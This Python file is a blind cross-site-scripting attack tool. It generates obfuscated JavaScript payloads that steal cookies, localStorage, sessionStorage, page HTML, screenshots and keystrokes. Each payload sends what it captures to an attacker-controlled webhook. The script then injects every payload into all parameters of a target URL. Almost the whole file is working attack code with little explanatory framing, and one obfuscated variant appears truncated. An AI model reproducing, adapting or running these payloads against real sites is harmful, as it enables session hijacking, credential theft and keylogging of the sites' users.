"""
Blind XSS & OOB (Out-of-Band) Exfiltration Engine
Stealth payloads that exfiltrate data to external webhook

⚠️ No alert() popups - Real-world data theft simulation
"""

import asyncio
import logging
import json
from typing import List, Dict, Optional, Set
from urllib.parse import urljoin, urlparse, quote
import httpx
from dataclasses import dataclass


@dataclass
class BlindXSSPayload:
    """Blind XSS payload definition"""
    name: str
    payload: str
    exfil_type: str  # cookies, localStorage, DOM, screenshot
    obfuscated: bool


class BlindXSSEngine:
    """
    Advanced Blind XSS detection with OOB data exfiltration
    Features:
    - Cookie stealing
    - LocalStorage exfiltration
    - Session hijacking
    - Keylogging
    - Screenshot capture
    - DOM content extraction
    """
    
    def __init__(self, webhook_url: str, timeout: int = 30):
        self.webhook_url = webhook_url
        self.timeout = timeout
        self.logger = logging.getLogger("BlindXSS")
        
        # Track tested targets
        self.tested_urls: Set[str] = set()
        self.injected_payloads: Dict[str, List[str]] = {}
    
    def generate_cookie_stealer(self, obfuscate: bool = True) -> str:
        """Generate cookie stealing payload"""
        if obfuscate:
            # Obfuscated version using eval + base64-like encoding
            payload = f"""<img src=x onerror="eval(atob('dmFyIGM9ZG9jdW1lbnQuY29va2ll;fetch(\\'""" + self.webhook_url + f"""/cookies\\',{{method:\\'POST\\',body:JSON.stringify({{cookies:c,url:location.href,time:Date.now()}})}})'))">"""
        else:
            payload = f"""<script>
fetch('{self.webhook_url}/cookies', {{
    method: 'POST',
    headers: {{'Content-Type': 'application/json'}},
    body: JSON.stringify({{
        cookies: document.cookie,
        url: window.location.href,
        userAgent: navigator.userAgent,
        timestamp: Date.now()
    }})
}});
</script>"""
        
        return payload
    
    def generate_localstorage_stealer(self, obfuscate: bool = True) -> str:
        """Generate localStorage exfiltration payload"""
        if obfuscate:
            payload = f"""<svg/onload="fetch('{self.webhook_url}/storage',{{method:'POST',body:JSON.stringify({{ls:localStorage,ss:sessionStorage,url:location.href}})}})">"""
        else:
            payload = f"""<script>
var data = {{
    localStorage: {{}},
    sessionStorage: {{}},
    cookies: document.cookie,
    url: window.location.href
}};

// Extract localStorage
for(var i=0; i<localStorage.length; i++) {{
    var key = localStorage.key(i);
    data.localStorage[key] = localStorage.getItem(key);
}}

// Extract sessionStorage  
for(var i=0; i<sessionStorage.length; i++) {{
    var key = sessionStorage.key(i);
    data.sessionStorage[key] = sessionStorage.getItem(key);
}}

fetch('{self.webhook_url}/storage', {{
    method: 'POST',
    headers: {{'Content-Type': 'application/json'}},
    body: JSON.stringify(data)
}});
</script>"""
        
        return payload
    
    def generate_keylogger(self, obfuscate: bool = True) -> str:
        """Generate keylogger payload"""
        if obfuscate:
            payload = f"""<img src=x onerror="var k='';document.onkeypress=function(e){{k+=e.key;if(k.length>50){{fetch('{self.webhook_url}/keys',{{method:'POST',body:JSON.stringify({{keys:k,url:location.href}})}});k=''}}}}">"""
        else:
            payload = f"""<script>
var keylog = '';
var logInterval = 5000; // Send every 5 seconds

document.addEventListener('keypress', function(e) {{
    keylog += e.key;
}});

setInterval(function() {{
    if(keylog.length > 0) {{
        fetch('{self.webhook_url}/keys', {{
            method: 'POST',
            headers: {{'Content-Type': 'application/json'}},
            body: JSON.stringify({{
                keys: keylog,
                url: window.location.href,
                timestamp: Date.now()
            }})
        }});
        keylog = '';
    }}
}}, logInterval);
</script>"""
        
        return payload
    
    def generate_dom_exfil(self, obfuscate: bool = True) -> str:
        """Generate DOM content exfiltration payload"""
        if obfuscate:
            payload = f"""<img src=x onerror="fetch('{self.webhook_url}/dom',{{method:'POST',body:JSON.stringify({{html:document.documentElement.outerHTML,url:location.href}})}})">"""
        else:
            payload = f"""<script>
fetch('{self.webhook_url}/dom', {{
    method: 'POST',
    headers: {{'Content-Type': 'application/json'}},
    body: JSON.stringify({{
        html: document.documentElement.outerHTML,
        title: document.title,
        url: window.location.href,
        referrer: document.referrer
    }})
}});
</script>"""
        
        return payload
    
    def generate_admin_panel_finder(self, obfuscate: bool = True) -> str:
        """Generate payload that searches for admin panels"""
        payload = f"""<script>
var adminPaths = [
    '/admin', '/administrator', '/wp-admin', '/admin.php',
    '/admin/login', '/admin/dashboard', '/backend',
    '/panel', '/control', '/manage'
];

async function findAdminPanel() {{
    var found = [];
    for(var path of adminPaths) {{
        try {{
            var resp = await fetch(path, {{method: 'HEAD'}});
            if(resp.status === 200 || resp.status === 401 || resp.status === 403) {{
                found.push({{path: path, status: resp.status}});
            }}
        }} catch(e) {{}}
    }}
    
    if(found.length > 0) {{
        fetch('{self.webhook_url}/admin_found', {{
            method: 'POST',
            headers: {{'Content-Type': 'application/json'}},
            body: JSON.stringify({{
                panels: found,
                url: window.location.href,
                cookies: document.cookie
            }})
        }});
    }}
}}

findAdminPanel();
</script>"""
        
        return payload
    
    def generate_screenshot_stealer(self, obfuscate: bool = True) -> str:
        """Generate screenshot capture payload (using html2canvas if available)"""
        payload = f"""<script>
// Check if html2canvas is available, if not load it
if(typeof html2canvas === 'undefined') {{
    var script = document.createElement('script');
    script.src = 'https://cdnjs.cloudflare.com/ajax/libs/html2canvas/1.4.1/html2canvas.min.js';
    script.onload = function() {{ captureScreen(); }};
    document.head.appendChild(script);
}} else {{
    captureScreen();
}}

function captureScreen() {{
    html2canvas(document.body).then(canvas => {{
        canvas.toBlob(blob => {{
            var formData = new FormData();
            formData.append('screenshot', blob);
            formData.append('url', window.location.href);
            formData.append('cookies', document.cookie);
            
            fetch('{self.webhook_url}/screenshot', {{
                method: 'POST',
                body: formData
            }});
        }});
    }});
}}
</script>"""
        
        return payload
    
    def generate_all_payloads(self, obfuscate: bool = True) -> List[BlindXSSPayload]:
        """Generate all blind XSS payloads"""
        payloads = [
            BlindXSSPayload(
                name="Cookie Stealer",
                payload=self.generate_cookie_stealer(obfuscate),
                exfil_type="cookies",
                obfuscated=obfuscate
            ),
            BlindXSSPayload(
                name="LocalStorage Stealer",
                payload=self.generate_localstorage_stealer(obfuscate),
                exfil_type="localStorage",
                obfuscated=obfuscate
            ),
            BlindXSSPayload(
                name="Keylogger",
                payload=self.generate_keylogger(obfuscate),
                exfil_type="keylog",
                obfuscated=obfuscate
            ),
            BlindXSSPayload(
                name="DOM Exfiltration",
                payload=self.generate_dom_exfil(obfuscate),
                exfil_type="dom",
                obfuscated=obfuscate
            ),
            BlindXSSPayload(
                name="Admin Panel Finder",
                payload=self.generate_admin_panel_finder(obfuscate),
                exfil_type="recon",
                obfuscated=obfuscate
            ),
        ]
        
        # Add polyglot payloads (work in multiple contexts)
        polyglots = [
            BlindXSSPayload(
                name="Polyglot - All Contexts",
                payload=f"""'"><svg/onload=fetch('{self.webhook_url}/hit',{{method:'POST',body:JSON.stringify({{cookies:document.cookie,url:location.href}})}})>""",
                exfil_type="cookies",
                obfuscated=False
            ),
            BlindXSSPayload(
                name="Polyglot - Attribute Break",
                payload=f"""' autofocus onfocus=fetch('{self.webhook_url}/hit',{{method:'POST',body:JSON.stringify({{cookies:document.cookie}})}}) x='""",
                exfil_type="cookies",
                obfuscated=False
            ),
        ]
        
        payloads.extend(polyglots)
        
        return payloads
    
    async def inject_payloads(self, url: str, parameters: Dict[str, str],
                             method: str = 'GET') -> List[Dict]:
        """
        Inject blind XSS payloads into all parameters
        Returns list of injection attempts
        """
        injections = []
        payloads = self.generate_all_payloads(obfuscate=True)
        
        self.logger.info(f"💉 {len(payloads)} Blind XSS payload'u enjekte ediliyor: {url}")
        
        async with httpx.AsyncClient(timeout=self.timeout, verify=False,
                                     follow_redirects=True) as client:
            for param_name in parameters:
                for payload_obj in payloads:
                    try:
                        if method.upper() == 'GET':
                            # Inject in GET parameter
                            params = parameters.copy()
                            params[param_name] = payload_obj.payload
                            
                            response = await client.get(url, params=params)
                            
                        else:
                            # Inject in POST data
                            data = parameters.copy()
                            data[param_name] = payload_obj.payload
                            
                            response = await client.post(url, data=data)
                        
                        injection = {
                            'url': url,
                            'parameter': param_name,
                            'payload_name': payload_obj.name,
                            'payload': payload_obj.payload,
                            'exfil_type': payload_obj.exfil_type,
                            'status_code': response.status_code,
                            'injected': True
                        }
                        
                        injections.append(injection)
                        
                        # Check if payload is reflected in response
                        if payload_obj.payload[:20] in response.text:
                            self.logger.warning(f"⚠️ Payload reflected: {param_name}")
                            injection['reflected'] = True
                        
                        self.logger.info(f"✅ Injected: {param_name} -> {payload_obj.name}")
                        
                        await asyncio.sleep(0.5)  # Rate limiting
                        
                    except Exception as e:
                        self.logger.error(f"Injection error: {e}")
                        injections.append({
                            'url': url,
                            'parameter': param_name,
                            'payload_name': payload_obj.name,
                            'error': str(e),
                            'injected': False
                        })
        
        # Store injections for tracking
        if url not in self.injected_payloads:
            self.injected_payloads[url] = []
        self.injected_payloads[url].extend(injections)
        
        return injections
    
    async def check_webhook_hits(self, webhook_check_url: Optional[str] = None) -> List[Dict]:
        """
        Check webhook for received hits (exfiltrated data)
        Works with services like Pipedream, RequestBin, Webhook.site
        """
        if not webhook_check_url:
            webhook_check_url = self.webhook_url.replace('/exfil', '/hits')
        
        self.logger.info(f"🔍 Webhook kontrol ediliyor: {webhook_check_url}")
        
        hits = []
        
        async with httpx.AsyncClient(timeout=self.timeout, verify=False) as client:
            try:
                response = await client.get(webhook_check_url)
                
                if response.status_code == 200:
                    try:
                        data = response.json()
                        
                        # Different webhook services have different formats
                        if isinstance(data, list):
                            hits = data
                        elif isinstance(data, dict) and 'data' in data:
                            hits = data['data']
                        
                        self.logger.info(f"✅ {len(hits)} webhook hit bulundu")
                        
                    except json.JSONDecodeError:
                        self.logger.warning("Webhook response is not JSON")
                
            except Exception as e:
                self.logger.error(f"Webhook check error: {e}")
        
        return hits
    
    def generate_report(self) -> Dict:
        """Generate blind XSS test report"""
        return {
            'tested_urls': list(self.tested_urls),
            'total_injections': sum(len(v) for v in self.injected_payloads.values()),
            'payloads_by_url': self.injected_payloads,
            'webhook_url': self.webhook_url
        }


# Test code
async def main():
    """Test the Blind XSS engine"""
    import sys
    
    if len(sys.argv) < 3:
        print("Usage: python blind_xss.py <target_url> <webhook_url>")
        print("Example: python blind_xss.py https://example.com?q=test https://webhook.site/your-id")
        sys.exit(1)
    
    logging.basicConfig(
        level=logging.INFO,
        format='%(asctime)s [%(levelname)s] %(name)s: %(message)s'
    )
    
    target = sys.argv[1]
    webhook = sys.argv[2]
    
    engine = BlindXSSEngine(webhook_url=webhook)
    
    print("\n" + "="*70)
    print("👻 BLIND XSS & OOB EXFILTRATION ENGINE")
    print("="*70)
    print(f"Target: {target}")
    print(f"Webhook: {webhook}")
    print("="*70 + "\n")
    
    # Generate payloads
    payloads = engine.generate_all_payloads(obfuscate=True)
    
    print(f"📦 Generated {len(payloads)} payloads:\n")
    for i, payload in enumerate(payloads, 1):
        print(f"[{i}] {payload.name}")
        print(f"    Type: {payload.exfil_type}")
        print(f"    Obfuscated: {payload.obfuscated}")
        print(f"    Preview: {payload.payload[:80]}...\n")
    
    # Test injection (example with dummy params)
    print("\n🔥 Injecting payloads...")
    test_params = {'q': 'test', 'search': 'demo'}
    injections = await engine.inject_payloads(target, test_params)
    
    print(f"\n✅ Injected {len(injections)} payloads")
    print(f"\n💡 Now visit the application with different user roles/sessions")
    print(f"   and check webhook for hits: {webhook}")


if __name__ == "__main__":
    asyncio.run(main())
